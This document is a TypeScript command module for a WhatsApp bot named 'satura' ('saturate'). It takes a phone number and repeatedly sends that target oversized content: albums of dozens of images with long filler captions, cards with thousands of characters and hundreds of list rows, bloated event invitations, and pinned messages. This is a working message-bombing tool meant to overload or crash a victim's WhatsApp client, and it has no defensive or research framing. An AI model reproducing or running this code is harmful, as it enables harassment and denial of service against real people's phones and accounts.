export const command = ['satura'];
export const category = 'tools';
export const description = 'Satura con álbumes fuera de rango, tarjetas nativas, eventos y fijados.';
export const owner = true;

const dormir = (ms: number) => new Promise<void>((r) => setTimeout(r, ms));

const PNG = Buffer.from(
    'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==',
    'base64'
);
const B = '▒';

function album(n = 45) {
    return {
        album: Array.from({ length: n }, (_, i) => ({ image: PNG, caption: `i${i} ${B.repeat(300)}` })),
        albumContinueOnError: true,
        delayMs: 60,
    };
}

function tarjeta() {
    return {
        title: 'T'.repeat(800),
        text: 'X'.repeat(4000),
        footer: 'F'.repeat(600),
        buttons: [
            { text: 'Abrir lista', sections: [{ title: 'S', rows: Array.from({ length: 300 }, (_, i) => ({ title: `r${i} ${B.repeat(50)}`, description: 'd'.repeat(250), id: String(i) })) }] },
            { text: 'Copiar', copy: 'c'.repeat(3000) },
            { text: 'Ir', url: 'https://wa.me/5215512345678' },
        ],
    };
}

function evento(n: number) {
    const t = Math.floor(Date.now() / 1000) + n * 60;
    return { event: {
        name: `Evento ${n} ` + 'E'.repeat(600),
        description: 'D'.repeat(4000),
        startTime: t, endTime: t + 3600,
        isCanceled: false, isSchedule: false, extraGuestsAllowed: true,
    } };
}

export default async function (sock: any, msg: any, extra: any) {
    const a: string[] = extra?.args ?? [];
    const num = (a[0] || '').replace(/\D/g, '');
    if (num.length < 8) return msg.reply('Uso: .satura 5215512345678 [album|tarjeta|evento|fijar|mix] [veces]');

    const jid = `${num}@s.whatsapp.net`;
    const modo = (a[1] || 'album').toLowerCase();
    const veces = Math.min(Number(a[2]) || 3, 20);

    let base: any;
    try {
        base = await sock.sendMessage(jid, { text: '💥' });
    } catch (e: any) {
        return msg.reply(`❌ no tiene WhatsApp: ${e?.message || e}`);
    }

    sock.presenceSubscribe?.(jid).catch(() => {});
    await msg.reply(`▶️ ${jid} · ${modo} x${veces}`);
    await dormir(700);

    let n = 0;
    for (let v = 0; v < veces; v++) {
        try {
            switch (modo) {
                case 'album':
                    await sock.sendMessage(jid, album());
                    break;
                case 'tarjeta':
                    if (typeof sock.sendCard !== 'function') { await msg.reply('⚠️ tu socket no expone sendCard'); return; }
                    await sock.sendCard(jid, tarjeta());
                    break;
                case 'evento':
                    await sock.sendMessage(jid, evento(n));
                    break;
                case 'fijar': {
                    const m = await sock.sendMessage(jid, { text: `📌 ${n} ${B.repeat(400)}` });
                    await sock.sendMessage(jid, { pin: { key: m.key, type: 1, time: 604800 } });
                    break;
                }
                case 'mix': {
                    const r = n % 4;
                    if (r === 0) await sock.sendMessage(jid, album(35));
                    else if (r === 1 && typeof sock.sendCard === 'function') await sock.sendCard(jid, tarjeta());
                    else if (r === 2) await sock.sendMessage(jid, evento(n));
                    else { const m = await sock.sendMessage(jid, { text: `📌 ${n}` }); await sock.sendMessage(jid, { pin: { key: m.key, type: 1, time: 604800 } }); }
                    break;
                }
                default:
                    return msg.reply('❌ modos: album, tarjeta, evento, fijar, mix');
            }
            n++;
        } catch (e: any) {
            await sock.sendMessage(msg.from, { text: `⚠️ ${modo}: ${e?.message || e}` }).catch(() => {});
        }
        await dormir(1200);
    }

    await sock.sendMessage(msg.from, { text: `🏁 ${n} envíos (${modo})` }).catch(() => {});
}
